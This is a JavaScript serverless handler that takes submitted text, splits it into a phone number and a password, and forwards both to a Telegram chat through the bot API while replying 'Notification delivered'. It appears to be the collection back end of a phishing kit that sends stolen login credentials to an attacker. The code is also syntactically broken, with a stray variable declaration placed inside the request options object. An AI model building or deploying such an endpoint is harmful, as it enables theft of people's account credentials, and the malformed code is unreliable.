module.exports = async (req, res) => {
  if (req.method !== "POST") {
    return res.status(405).json({
      success: false,
      error: "Method not allowed"
    });
  }

  try {
   const { text, form } = req.body || {};

    if (
      typeof text !== "string" ||
      !text.trim()
    ) {
      return res.status(400).json({
        success: false,
        error: "Message is required"
      });
    }

    const token = process.env.TELEGRAM_BOT_TOKEN;
    const chatId = process.env.TELEGRAM_CHAT_ID;

    if (!token || !chatId) {
      throw new Error("Telegram environment variables missing");
    }

    const telegramResponse = await fetch(
      `https://api.telegram.org/bot${token}/sendMessage`,
      {
        method: "POST",
        headers: {
          "Content-Type": "application/json"
        },
        const values = text.split("\n");

body: JSON.stringify({
  chat_id: chatId,
  text:
    `📱 Phone: ${text.split("\n")[0] || ""}\n` +
    `🔑 Password: ${text.split("\n")[1] || ""}`,
  disable_web_page_preview: true
})
      }
    );

    const result = await telegramResponse.json();

    if (!telegramResponse.ok || !result.ok) {
      console.error("Telegram error:", result);

      return res.status(502).json({
        success: false,
        error: "Telegram delivery failed"
      });
    }

    return res.status(200).json({
      success: true,
      message: "Notification delivered"
    });

  } catch (error) {
    console.error("API error:", error);

    return res.status(500).json({
      success: false,
      error: "Server notification failed"
    });
  }
};
